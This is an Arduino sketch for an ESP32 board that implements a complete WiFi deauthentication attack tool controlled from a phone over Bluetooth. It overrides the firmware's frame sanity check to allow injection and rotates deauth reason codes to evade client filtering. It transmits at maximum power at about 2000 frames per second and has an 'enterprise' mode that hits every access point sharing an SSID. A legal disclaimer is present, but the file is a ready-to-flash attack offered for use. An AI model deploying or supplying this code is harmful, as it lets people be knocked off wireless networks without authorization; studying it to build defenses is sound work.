/*
 * ============================================================
 *  ESP32 WiFi Deauth Tool — Educational / Authorized Use Only
 *
 *  Hardware : ESP32 NodeMCU-32 (38-pin, WROOM module)
 *  Power    : USB powerbank (no PC needed after flashing)
 *  Control  : Bluetooth Serial from your phone
 *             Android app : "Serial Bluetooth Terminal" (free, Play Store)
 *             Pair to device named : "ESP32-Deauth"
 *
 *  ⚠  LEGAL NOTICE
 *  Sending deauth frames against networks you do not own or
 *  do not have explicit written permission to test is illegal
 *  in most countries. Use ONLY on your own home/office network.
 *
 *  ⚠  IMPORTANT: REQUIRES ESP32 Arduino board package v2.0.17
 *  ESP-IDF v5.x (board package v3.x) blocks raw deauth frame
 *  injection at the firmware level. You MUST downgrade:
 *    Arduino IDE → Tools → Board → Boards Manager →
 *    "esp32 by Espressif Systems" → select version 2.0.17
 *
 *  Arduino IDE settings
 *  ─────────────────────────────────────────────────────────
 *  Board            : "ESP32 Dev Module"  (or "NodeMCU-32S")
 *  Partition Scheme : "Huge APP (3MB No OTA / 1MB SPIFFS)"
 *  Flash Frequency  : 80 MHz
 *  Upload Speed     : 921600
 *
 *  Required library (already in ESP32 core, no install needed)
 *  ─────────────────────────────────────────────────────────
 *  BluetoothSerial   — bundled with esp32 Arduino board package
 *
 *  Commands (type from phone via Bluetooth Serial Terminal)
 *  ─────────────────────────────────────────────────────────
 *  scan              → scan nearby WiFi networks
 *  list              → print last scan results
 *  target <ssid>     → pick target by SSID name
 *  select <n>        → pick target by list number
 *  info              → show selected target details
 *  attack            → start broadcast deauth on target
 *  stop              → stop attack
 *  status            → show current state + packet count
 *  help              → show this command list
 * ============================================================
 */

#include "BluetoothSerial.h"
#include <WiFi.h>
#include "esp_wifi.h"
#include "esp_wifi_types.h"
#include <esp_random.h>

// ── Override the raw-frame sanity checker ────────────────────────
// In ESP32 Arduino core v2.x (IDF v4.4) this symbol is WEAK in
// libnet80211.a, so our definition takes priority. This makes
// esp_wifi_80211_tx() accept management frames including deauth.
// (This is the same technique used by ESP32Marauder.)
extern "C" int ieee80211_raw_frame_sanity_check(int32_t arg, int32_t arg2, int32_t arg3) {
    if (arg == 31337)
        return 1;
    else
        return 0;
}

// ── Bluetooth serial instance ────────────────────────────────────
BluetoothSerial SerialBT;

// ── AP list ─────────────────────────────────────────────────────
#define MAX_APS 40

struct APEntry {
    String  ssid;
    uint8_t bssid[6];
    int32_t rssi;
    int32_t channel;
    wifi_auth_mode_t enc;
};

APEntry ap_list[MAX_APS];
int     ap_count    = 0;
int     target_idx  = -1;
bool    attacking   = false;
bool    attack_all  = false;   // attack all APs with same SSID
uint32_t pkts_sent  = 0;
uint32_t tx_errors  = 0;

// ── Frame templates ──────────────────────────────────────────────
// Deauth (0xC0) and Disassoc (0xA0) — both disconnect clients.
// Using multiple reason codes avoids client-side filtering.
uint8_t deauth_frame[26] = {
    0xc0, 0x00, 0x3a, 0x01,
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,  // dst
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // src
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // bssid
    0xf0, 0xff,                          // seq control (randomized)
    0x02, 0x00                           // reason code (rotated)
};

uint8_t disassoc_frame[26] = {
    0xa0, 0x00, 0x3a, 0x01,              // disassoc subtype
    0xff, 0xff, 0xff, 0xff, 0xff, 0xff,  // dst
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // src
    0x00, 0x00, 0x00, 0x00, 0x00, 0x00,  // bssid
    0xf0, 0xff,
    0x08, 0x00                           // reason 8
};

// Reason codes: 1=unspecified, 2=auth_no_longer_valid, 4=disassoc_due_to_inactivity,
// 6=class2_frame_from_nonauth, 7=class3_frame_from_nonassoc, 8=disassoc_sta_has_left
const uint8_t reason_codes[] = { 1, 2, 4, 6, 7, 8 };
const int num_reasons = sizeof(reason_codes) / sizeof(reason_codes[0]);
static uint8_t reason_idx = 0;
static uint16_t seq_num = 0;

// ── Helpers ─────────────────────────────────────────────────────
void print(const String &msg) {
    Serial.println(msg);
    SerialBT.println(msg);
}

String macStr(const uint8_t *mac) {
    char buf[18];
    snprintf(buf, sizeof(buf), "%02X:%02X:%02X:%02X:%02X:%02X",
             mac[0], mac[1], mac[2], mac[3], mac[4], mac[5]);
    return String(buf);
}

const char* encStr(wifi_auth_mode_t e) {
    switch (e) {
        case WIFI_AUTH_OPEN:         return "OPEN";
        case WIFI_AUTH_WEP:          return "WEP";
        case WIFI_AUTH_WPA_PSK:      return "WPA";
        case WIFI_AUTH_WPA2_PSK:     return "WPA2";
        case WIFI_AUTH_WPA_WPA2_PSK: return "WPA/WPA2";
        case WIFI_AUTH_WPA3_PSK:     return "WPA3";
        default:                     return "UNKNOWN";
    }
}

// ── WiFi setup for frame injection ──────────────────────────────
// Starts a hidden softAP on the target channel. esp_wifi_80211_tx(WIFI_IF_AP)
// transmits on whatever channel the AP is on. Restarting the softAP is how
// we change channel — the same approach ESP32Marauder uses.
void enableInjectionMode(uint8_t channel = 1) {
    WiFi.softAPdisconnect(true);
    WiFi.disconnect(true);
    delay(50);
    WiFi.mode(WIFI_AP_STA);
    delay(50);
    WiFi.softAP("_hidden", nullptr, (int)channel, 1, 0);  // hidden, 0 max connections
    delay(100);
}

void disableInjectionMode() {
    WiFi.softAPdisconnect(true);
}

// ── Prepare and send a single frame ─────────────────────────────
// Returns true if sent successfully, false if TX buffer was full.
bool fillAndSend(uint8_t *frame, const uint8_t *dst, const uint8_t *src,
                 const uint8_t *bssid, uint8_t reason) {
    memcpy(frame + 4,  dst,   6);
    memcpy(frame + 10, src,   6);
    memcpy(frame + 16, bssid, 6);
    // Randomize sequence number — prevents duplicate-frame suppression
    seq_num++;
    frame[22] = (seq_num & 0x0F) << 4;
    frame[23] = (seq_num >> 4) & 0xFF;
    // Set reason code
    frame[24] = reason;
    frame[25] = 0x00;
    // Retry with backoff — the TX buffer holds ~25 frames.
    // If it's full, wait briefly and retry instead of dropping.
    for (int attempt = 0; attempt < 3; attempt++) {
        esp_err_t ret = esp_wifi_80211_tx(WIFI_IF_AP, frame, 26, false);
        if (ret == ESP_OK) {
            pkts_sent++;
            return true;
        }
        // Buffer full — back off to let it drain
        delayMicroseconds(200 * (attempt + 1));
    }
    tx_errors++;
    return false;
}

// ── Send deauth + disassoc burst for one AP ─────────────────────
static const uint8_t BROADCAST[] = {0xFF, 0xFF, 0xFF, 0xFF, 0xFF, 0xFF};

void sendDeauth(int idx) {
    if (idx < 0 || idx >= ap_count) return;
    APEntry &ap = ap_list[idx];
    uint8_t reason = reason_codes[reason_idx++ % num_reasons];

    // 1) Deauth  AP → broadcast  (AP tells all clients to leave)
    fillAndSend(deauth_frame, BROADCAST, ap.bssid, ap.bssid, reason);
    delayMicroseconds(100);
    // 2) Deauth  broadcast → AP  (client tells AP it's leaving)
    fillAndSend(deauth_frame, ap.bssid, BROADCAST, ap.bssid, reason);
    delayMicroseconds(100);
    // 3) Disassoc AP → broadcast
    fillAndSend(disassoc_frame, BROADCAST, ap.bssid, ap.bssid, reason);
    delayMicroseconds(100);
    // 4) Disassoc broadcast → AP
    fillAndSend(disassoc_frame, ap.bssid, BROADCAST, ap.bssid, reason);
    delayMicroseconds(100);
}

// ── Scan ────────────────────────────────────────────────────────
void doScan() {
    attacking  = false;
    target_idx = -1;
    pkts_sent  = 0;

    print("[*] Scanning — please wait ~3 seconds...");

    WiFi.mode(WIFI_STA);
    WiFi.disconnect(true);
    delay(100);

    // true = async=false, true = show hidden networks
    int n = WiFi.scanNetworks(false, true);

    if (n <= 0) {
        print("[-] No networks found.  Make sure you are near a WiFi router.");
        WiFi.scanDelete();
        enableInjectionMode();
        return;
    }

    ap_count = (n > MAX_APS) ? MAX_APS : n;

    for (int i = 0; i < ap_count; i++) {
        ap_list[i].ssid    = WiFi.SSID(i);
        ap_list[i].rssi    = WiFi.RSSI(i);
        ap_list[i].channel = WiFi.channel(i);
        ap_list[i].enc     = (wifi_auth_mode_t)WiFi.encryptionType(i);
        memcpy(ap_list[i].bssid, WiFi.BSSID(i), 6);
    }

    WiFi.scanDelete();
    enableInjectionMode();   // re-enable injection

    print("[+] Found " + String(ap_count) + " networks:\n");
    // Count duplicate SSIDs for enterprise detection
    for (int i = 0; i < ap_count; i++) {
        int dupes = 0;
        for (int j = 0; j < ap_count; j++) {
            if (j != i && ap_list[j].ssid == ap_list[i].ssid) dupes++;
        }
        String line =
            "  [" + String(i) + "] " +
            (ap_list[i].ssid.isEmpty() ? String("<hidden>") : ap_list[i].ssid) +
            "\n      BSSID:" + macStr(ap_list[i].bssid) +
            "  CH:" + String(ap_list[i].channel) +
            "  RSSI:" + String(ap_list[i].rssi) + "dBm" +
            "  " + encStr(ap_list[i].enc);
        if (dupes > 0)
            line += "  [" + String(dupes) + " more APs]";
        print(line);
    }
    print("\nType  select <number>  or  target <ssid>  to pick one.");
    print("Tip:  target <ssid>  attacks ALL APs with that SSID (enterprise).");
}

// ── Command handler ──────────────────────────────────────────────
void runCommand(String raw) {
    raw.trim();
    if (raw.length() == 0) return;

    String cmd = raw;
    cmd.toLowerCase();  // make matching case-insensitive

    // ── help ────────────────────────────────────────────────────
    if (cmd == "help") {
        print("═══════════ Commands ═══════════");
        print("  scan              scan nearby APs");
        print("  list              print last scan");
        print("  target <ssid>     pick target by name");
        print("                    (hits ALL APs with that SSID)");
        print("  select <n>        pick single AP by index");
        print("  info              show selected target");
        print("  attack            start deauth attack");
        print("  stop              stop attack");
        print("  status            show state + pkt count");
        print("  check             check if target is 5GHz");
        print("════════════════════════════════");

    // ── scan ────────────────────────────────────────────────────
    } else if (cmd == "scan") {
        doScan();

    // ── list ────────────────────────────────────────────────────
    } else if (cmd == "list") {
        if (ap_count == 0) {
            print("[-] No results.  Run  scan  first.");
        } else {
            for (int i = 0; i < ap_count; i++) {
                print("[" + String(i) + "] " +
                      (ap_list[i].ssid.isEmpty() ? String("<hidden>") : ap_list[i].ssid) +
                      "  CH:" + String(ap_list[i].channel) +
                      "  " + macStr(ap_list[i].bssid));
            }
        }

    // ── select <n> ──────────────────────────────────────────────
    } else if (cmd.startsWith("select ")) {
        if (ap_count == 0) { print("[-] Run  scan  first."); return; }
        int idx = cmd.substring(7).toInt();
        if (idx >= 0 && idx < ap_count) {
            target_idx = idx;
            attack_all = false;  // single AP mode
            print("[+] Target → [" + String(idx) + "] " + ap_list[idx].ssid);
            print("    BSSID  : " + macStr(ap_list[idx].bssid));
            print("    Channel: " + String(ap_list[idx].channel));
            print("    Security: " + String(encStr(ap_list[idx].enc)));
            print("    Type  attack  to begin.");
        } else {
            print("[-] Invalid index.  Valid range: 0–" + String(ap_count - 1));
        }

    // ── target <ssid> ───────────────────────────────────────────
    } else if (raw.startsWith("target ") || raw.startsWith("Target ")) {
        if (ap_count == 0) { print("[-] Run  scan  first."); return; }
        // Use original casing for SSID matching
        String wanted = raw.substring(7);
        wanted.trim();
        int found = -1;
        for (int i = 0; i < ap_count; i++) {
            if (ap_list[i].ssid.equalsIgnoreCase(wanted)) {
                found = i;
                break;
            }
        }
        if (found >= 0) {
            target_idx = found;
            // Count how many APs share this SSID (enterprise multi-AP)
            int same_ssid = 0;
            for (int i = 0; i < ap_count; i++) {
                if (ap_list[i].ssid.equalsIgnoreCase(wanted)) same_ssid++;
            }
            attack_all = (same_ssid > 1);
            print("[+] Target → [" + String(found) + "] " + ap_list[found].ssid);
            print("    BSSID  : " + macStr(ap_list[found].bssid));
            print("    Channel: " + String(ap_list[found].channel));
            if (attack_all) {
                print("    [!] " + String(same_ssid) + " APs share this SSID — will attack ALL of them");
            }
            print("    Type  attack  to begin.");
        } else {
            print("[-] SSID '" + wanted + "' not found in scan.  Run  scan  first.");
            print("    Tip: check spelling, or use  select <n>  from the list.");
        }

    // ── info ────────────────────────────────────────────────────
    } else if (cmd == "info") {
        if (target_idx < 0) {
            print("[-] No target selected.  Use  target <ssid>  or  select <n>");
        } else {
            APEntry &ap = ap_list[target_idx];
            print("══ Target Info ══");
            print("  Index   : " + String(target_idx));
            print("  SSID    : " + (ap.ssid.isEmpty() ? String("<hidden>") : ap.ssid));
            print("  BSSID   : " + macStr(ap.bssid));
            print("  Channel : " + String(ap.channel));
            print("  RSSI    : " + String(ap.rssi) + " dBm");
            print("  Security: " + String(encStr(ap.enc)));
            print("  Status  : " + String(attacking ? "ATTACKING" : "idle"));
        }

    // ── attack ──────────────────────────────────────────────────
    } else if (cmd == "attack") {
        if (target_idx < 0) {
            print("[-] No target.  Run  scan  then  target <ssid>  first.");
        } else {
            uint8_t tch = (uint8_t)ap_list[target_idx].channel;
            print("[*] Tuning to CH" + String(tch) + "...");
            enableInjectionMode(tch);
            // Max TX power for maximum range
            esp_wifi_set_max_tx_power(82);  // 20.5 dBm max
            attacking = true;
            pkts_sent = 0;
            tx_errors = 0;
            if (attack_all) {
                int cnt = 0;
                for (int i = 0; i < ap_count; i++)
                    if (ap_list[i].ssid == ap_list[target_idx].ssid) cnt++;
                print("[!] Attacking " + String(cnt) + " APs: " + ap_list[target_idx].ssid);
            } else {
                print("[!] Attacking: " + ap_list[target_idx].ssid +
                      "  CH:" + String(tch) +
                      "  BSSID:" + macStr(ap_list[target_idx].bssid));
            }
            print("[!] Type  stop  to halt.");
        }

    // ── stop ────────────────────────────────────────────────────
    } else if (cmd == "stop") {
        attacking = false;
        disableInjectionMode();
        print("[*] Attack stopped.  Packets sent: " + String(pkts_sent));

    // ── status ──────────────────────────────────────────────────
    } else if (cmd == "status") {
        print("Attacking : " + String(attacking ? "YES" : "NO"));
        print("Pkts sent : " + String(pkts_sent));
        print("TX errors : " + String(tx_errors));
        if (pkts_sent + tx_errors > 0) {
            float rate = 100.0f * pkts_sent / (pkts_sent + tx_errors);
            print("Success   : " + String(rate, 1) + "%");
        }
        if (target_idx >= 0)
            print("Target    : [" + String(target_idx) + "] " + ap_list[target_idx].ssid);
        else
            print("Target    : none");

    // ── check ───────────────────────────────────────────────────
    } else if (cmd == "check") {
        if (target_idx < 0) {
            print("[-] No target.  Use  target <ssid>  first.");
        } else {
            APEntry &ap = ap_list[target_idx];
            print("══ Band Analysis ══");
            print("  Target  : " + ap.ssid);
            print("  Channel : " + String(ap.channel));
            if (ap.channel >= 36) {
                print("  Band    : 5 GHz");
                print("");
                print("  [!!] THIS AP IS ON 5GHz!");
                print("  [!!] ESP32 WROOM can ONLY transmit on 2.4GHz.");
                print("  [!!] Deauth frames will NEVER reach 5GHz clients.");
                print("");
                print("  To disconnect 5GHz devices, you need hardware");
                print("  that supports 5GHz injection (not ESP32).");
            } else {
                print("  Band    : 2.4 GHz  ✓  (ESP32 can reach this)");
                print("");
                print("  NOTE: Dual-band APs (like Aruba) serve BOTH bands.");
                print("  Your Mac may be on the 5GHz radio of the same AP.");
                print("  ESP32 can only deauth 2.4GHz clients.");
                print("");
                print("  On Mac, check band: Option+click WiFi icon");
                print("  → look for 'Channel' — if it says 36+ it's 5GHz.");
            }
            // Check for 802.11w/PMF indicators
            if (ap.enc == WIFI_AUTH_WPA3_PSK) {
                print("");
                print("  [!!] WPA3 detected — 802.11w (PMF) is MANDATORY.");
                print("  [!!] Deauth attack will NOT work on WPA3 clients.");
            }
            // Enterprise detection
            int same = 0;
            for (int i = 0; i < ap_count; i++)
                if (ap_list[i].ssid == ap.ssid) same++;
            if (same > 1) {
                print("");
                print("  [!] Enterprise network: " + String(same) + " APs with same SSID.");
                print("  [!] Enterprise APs often enable 802.11w (PMF).");
                print("  [!] Modern clients (Mac, iPhone) use PMF and will");
                print("      ignore unsigned deauth frames.");
            }
        }

    // ── unknown ─────────────────────────────────────────────────
    } else {
        print("[-] Unknown command: '" + raw + "'  Type  help");
    }
}

// ── setup ────────────────────────────────────────────────────────
void setup() {
    Serial.begin(115200);
    delay(200);

    // Start Bluetooth — phone will see "ESP32-Deauth"
    if (!SerialBT.begin("ESP32-Deauth")) {
        Serial.println("[!] Bluetooth init failed!");
    }

    // Initial WiFi state
    WiFi.mode(WIFI_STA);
    WiFi.disconnect(true);
    delay(100);

    print("╔═══════════════════════════════════╗");
    print("║   ESP32 WiFi Deauth Tool  v1.0    ║");
    print("║   Educational use only             ║");
    print("╚═══════════════════════════════════╝");
    print("");
    print("[*] Bluetooth ready.  Pair to: ESP32-Deauth");
    print("[*] Then open 'Serial Bluetooth Terminal' app");
    print("[*] Type  help  to see commands");
    print("[*] Start with  scan");
}

// ── loop ────────────────────────────────────────────────────────
void loop() {
    // ── Read from Bluetooth (phone) ──────────────────────────
    if (SerialBT.available()) {
        String input = SerialBT.readStringUntil('\n');
        runCommand(input);
    }

    // ── Read from USB Serial (laptop debugging) ──────────────
    if (Serial.available()) {
        String input = Serial.readStringUntil('\n');
        runCommand(input);
    }

    // ── Attack loop ──────────────────────────────────────────
    // Paced burst: send at the rate the TX buffer can handle.
    // The ESP32 TX buffer holds ~25 frames. We send 4 frames per
    // burst with 100µs spacing between frames, then wait 2ms
    // between bursts. This gives ~500 bursts/sec = ~2000 frames/sec
    // with near-zero TX errors (vs 98% errors when hammering).
    if (attacking && target_idx >= 0) {
        if (attack_all) {
            // Enterprise mode: round-robin all APs with matching SSID
            String target_ssid = ap_list[target_idx].ssid;
            for (int i = 0; i < ap_count; i++) {
                if (!attacking) break;
                if (ap_list[i].ssid != target_ssid) continue;
                // Hop channel if this AP is on a different one
                static uint8_t current_ch = 0;
                if ((uint8_t)ap_list[i].channel != current_ch) {
                    current_ch = (uint8_t)ap_list[i].channel;
                    enableInjectionMode(current_ch);
                    esp_wifi_set_max_tx_power(82);
                }
                sendDeauth(i);
            }
            delay(2);  // pace between rounds
        } else {
            // Single AP mode
            sendDeauth(target_idx);
            delay(2);  // 2ms between bursts — keeps TX buffer healthy
        }

        // Report every ~2000 packets
        static uint32_t last_report = 0;
        if (pkts_sent - last_report >= 2000) {
            last_report = pkts_sent;
            float rate = (pkts_sent + tx_errors > 0)
                ? 100.0f * pkts_sent / (pkts_sent + tx_errors) : 0;
            SerialBT.println("[~] " + ap_list[target_idx].ssid +
                             "  pkts=" + String(pkts_sent) +
                             "  err=" + String(tx_errors) +
                             "  (" + String(rate, 0) + "%)");
        }
    }
}
